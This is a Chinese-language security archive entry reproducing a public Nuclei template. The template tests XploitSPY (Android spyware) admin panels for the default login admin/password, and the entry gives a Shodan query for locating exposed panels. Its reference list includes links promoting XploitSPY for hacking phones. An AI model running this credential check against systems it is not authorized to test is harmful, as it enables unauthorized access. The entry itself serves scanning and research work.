---
title: 'xploitspy-default-login: XploitSPY - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: XploitSPY
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xploitspy/xploitspy-default-login.yaml
biupoc_url: https://poc.biu.life/ti/1DHPbGUz2PB7BZFU38s_COmQDtw9VkgQq22KS0bCO2Leb9Kas2z2q1_0kJYOoEAQILcftTUrV5aLI7Xi1Jv9oA
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/8328
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xploitspy/xploitspy-default-login.yaml
- https://github.com/XploitWizer-Community/XploitSPY
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/xploitspy/xploitspy-default-login.yaml
- https://www.pcrisk.com/removal-guides/29626-xploitspy-malware-android
- https://anonsagar.com/how-to-install-and-use-xploitspy-in-termux/
- https://hackers-hub.com/xploitspy-hack-android-device/
- https://github.com/rc-chuah/XploitSPY-Old
- https://secnhack.in/spy-on-any-android-phone-xploitspy/
- https://www.techncyber.com/2020/04/using-xploitspy-to-hack-andoid.html
---

# xploitspy-default-login: XploitSPY - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1DHPbGUz2PB7BZFU38s_COmQDtw9VkgQq22KS0bCO2Leb9Kas2z2q1_0kJYOoEAQILcftTUrV5aLI7Xi1Jv9oA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：XploitSPY
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Default login and password to access administrator panel

## PoC

```yaml
id: xploitspy-default-login

info:
  name: XploitSPY - Default Login
  author: andreluna
  severity: high
  description: |
    Default login and password to access administrator panel
  reference:
    - https://github.com/XploitWizer-Community/XploitSPY
  metadata:
    max-request: 1
    shodan-query: html:XploitSPY
  tags: xploitspy,default-login,vuln

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{RootURL}}/login

        username={{user}}&password={{pass}}&hostname={{Hostname}}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - password
    redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Change Password"
          - "Logout"
          - "XploitSPY"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402204bc6556accb96ce20d491d2dce90b2226146f46487c8b069c41bbf2765cee41b02204bd7d9465f31e731831e81bf1c6ec6d7917df2bb35a8bd3f5c47257eea72ddc4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xploitspy-default-login-xploitspy-default-login.yaml`](../../pocs/2025/2025_xploitspy-default-login-xploitspy-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/issues/8328
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xploitspy/xploitspy-default-login.yaml
- https://github.com/XploitWizer-Community/XploitSPY
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/xploitspy/xploitspy-default-login.yaml
- https://www.pcrisk.com/removal-guides/29626-xploitspy-malware-android
- https://anonsagar.com/how-to-install-and-use-xploitspy-in-termux/
- https://hackers-hub.com/xploitspy-hack-android-device/
- https://github.com/rc-chuah/XploitSPY-Old
- https://secnhack.in/spy-on-any-android-phone-xploitspy/
- https://www.techncyber.com/2020/04/using-xploitspy-to-hack-andoid.html
